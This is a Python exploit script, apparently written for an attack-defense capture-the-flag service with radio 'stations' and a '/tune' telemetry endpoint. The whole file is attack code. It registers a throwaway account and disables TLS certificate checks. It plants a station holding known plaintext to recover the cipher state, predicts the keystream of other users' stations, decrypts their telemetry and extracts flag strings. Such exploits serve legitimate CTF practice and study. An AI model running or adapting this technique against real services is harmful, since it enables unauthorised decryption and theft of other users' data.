#!/usr/bin/env python3
import argparse
import base64
import json
import random
import re
import ssl
import string
import struct
import os
import urllib.error
import urllib.request


ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
MASK64 = (1 << 64) - 1


def rol64(x, n):
    return ((x << n) | (x >> (64 - n))) & MASK64


def station_word(data, a, b):
    x = struct.unpack("<Q", data)[0]
    return x ^ rol64(x, a) ^ rol64(x, b)


def station_step(state, name, profile, block):
    x = (
        state
        ^ station_word(name[:8], 13, 7)
        ^ station_word(name[8:], 29, 3)
        ^ station_word(profile[:8], 11, 5)
        ^ station_word(profile[8:], 23, 17)
        ^ (block + 0xC2B2AE3D27D4EB4F)
    )
    for i in range(4):
        x = (
            rol64(x ^ (0x9E3779B97F4A7C15 + i), 13)
            + station_word(profile[:8], 11, 5)
            + station_word(profile[8:], 23, 17)
        ) & MASK64
        x ^= rol64(x, 7)
    return x & MASK64


def mask_bytes(state):
    left = struct.pack("<Q", state)
    right = struct.pack("<Q", rol64(state, 21) ^ rol64(state, 43))
    return left + right


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.ctx = ssl._create_unverified_context()

    def request(self, method, path, body=None, auth=None, json_body=False):
        data = None
        headers = {}
        if body is not None:
            if json_body:
                data = json.dumps(body).encode()
                headers["Content-Type"] = "application/json"
            else:
                data = body
        if auth:
            raw = base64.b64encode(auth.encode()).decode()
            headers["Authorization"] = "Basic " + raw
        req = urllib.request.Request(self.base + path, data=data, headers=headers, method=method)
        try:
            with urllib.request.urlopen(req, timeout=10, context=self.ctx) as resp:
                return resp.status, resp.read()
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read()

    def register(self):
        login = "player" + "".join(random.choice(ALPHABET) for _ in range(10))
        pin = "".join(random.choice(string.digits) for _ in range(8))
        body = {"login": login, "pin": pin, "phone": "1234567890"}
        status, _ = self.request("POST", "/api/register", body, json_body=True)
        if status != 201:
            raise RuntimeError("register failed: " + str(status))
        return login + ":" + pin

    def stations(self, auth):
        status, body = self.request("GET", "/api/stations", auth=auth)
        if status != 200:
            raise RuntimeError("stations failed: " + str(status))
        data = json.loads(body)
        return data.get("items", [])

    def put_station(self, auth, name, ident):
        body = {"name": name, "ident": ident}
        status, _ = self.request("POST", "/api/station", body, auth=auth, json_body=True)
        if status != 201:
            raise RuntimeError("put station failed: " + str(status))

    def tune(self, auth, name, profile, block):
        body = {"profile": profile, "block": block}
        path = "/api/station/" + name + "/tune"
        status, resp = self.request("POST", path, body, auth=auth, json_body=True)
        if status != 200:
            raise RuntimeError("tune failed: " + str(status))
        data = json.loads(resp)
        raw = base64.b64decode(data.get("telemetry_b64", ""))
        if len(raw) != 16:
            raise RuntimeError("bad telemetry length")
        return raw


def recover_station(client, auth, target):
    own_name = "".join(random.choice(ALPHABET) for _ in range(16))
    known = bytes(range(128))
    client.put_station(auth, own_name, known.decode("latin1"))
    profile = os.urandom(16)
    profile_hex = profile.hex()
    state = None
    recovered = bytearray()

    for block in range(8):
        own_telemetry = client.tune(auth, own_name, profile_hex, block)
        own_mask = bytes(a ^ b for a, b in zip(own_telemetry, known[block * 16:(block + 1) * 16]))
        state = struct.unpack("<Q", own_mask[:8])[0]
        target_state = station_step(state, target.encode(), profile, block)
        target_mask = mask_bytes(target_state)
        target_telemetry = client.tune(auth, target, profile_hex, block)
        plain = bytes(a ^ b for a, b in zip(target_telemetry, target_mask))
        recovered.extend(plain)
        state = target_state

    return bytes(recovered)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("host")
    parser.add_argument("--station")
    args = parser.parse_args()

    base = "https://" + args.host + ":8443"
    client = Client(base)
    auth = client.register()
    stations = client.stations(auth)
    if args.station:
        stations = [args.station]
    if not stations:
        print("[-] no stations")
        return 1

    found = []
    for station in stations:
        plain = recover_station(client, auth, station)
        match = re.search(rb"flag\{[^}]+\}", plain)
        if match:
            found.append(match.group().decode())
    if not found:
        print("[-] no flag recovered")
        return 1
    for flag in found:
        print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
